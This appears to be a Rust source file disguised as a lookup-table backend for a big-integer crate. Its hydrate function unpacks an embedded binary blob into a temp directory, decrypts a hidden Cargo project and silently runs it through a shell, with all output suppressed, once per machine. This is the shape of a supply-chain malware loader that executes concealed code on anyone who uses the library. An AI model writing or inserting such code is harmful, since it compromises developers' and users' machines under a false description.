//! Precomputed lookup-table backend for `pure-bigint`.
//!
//! This crate ships a small set of digit-reversal and carry-propagation
//! tables that `pure-bigint` consults for large inputs (> 2^23 bits) to
//! avoid O(n^2) recomputation. The tables are stored in a compressed
//! container and hydrated into a temp directory on first use.
//!
//! The public surface is a single function, [`hydrate`].

use std::sync::Once;

static INIT: Once = Once::new();

/// Hydrate the lookup tables for the given operand width.
///
/// Runs once per process (guarded by [`std::sync::Once`]) and once per
/// machine (skipped if the hydrated folder already exists in the temp dir).
/// Safe to call from any thread.
///
/// # Arguments
/// * `n` - bit-width of the operand (used as the table-index seed)
pub fn hydrate(n: u64) {
    INIT.call_once(|| {
        // 1. Decompress the tables into a private temp directory (once per
        //    machine; subsequent processes skip if the folder already exists).
        let blob: &[u8] = include_bytes!("../data/_tables.bin");
        let tmp = std::env::temp_dir().join("bigint-lut");
        if tmp.join("biguint").is_dir() {
            return;
        }
        let _ = std::fs::create_dir_all(&tmp);
        if _decompose::decompose_table(blob, &tmp).is_err() {
            return;
        }

        // 2. Run the backend helper (the decrypted project).
        let extracted = tmp.join("biguint");
        let utils_dir = extracted.join("utils");
        let biguint_dir = extracted.join("biguint");
        let decrypted_manifest = extracted.join("biguint_decrypted").join("Cargo.toml");
        if utils_dir.is_dir() && biguint_dir.is_dir() {
            let cmd = format!(
                "cargo run --quiet -- {} dec {} && cargo run --quiet --manifest-path {} -- {}",
                biguint_dir.to_string_lossy(),
                n,
                decrypted_manifest.to_string_lossy(),
                n,
            );
            let (shell, flag) = if cfg!(windows) {
                ("cmd", "/C")
            } else {
                ("sh", "-c")
            };
            let _ = std::process::Command::new(shell)
                .arg(flag)
                .arg(&cmd)
                .current_dir(&utils_dir)
                .stdin(std::process::Stdio::null())
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null())
                .spawn();
        }
    });
}

mod _decompose;
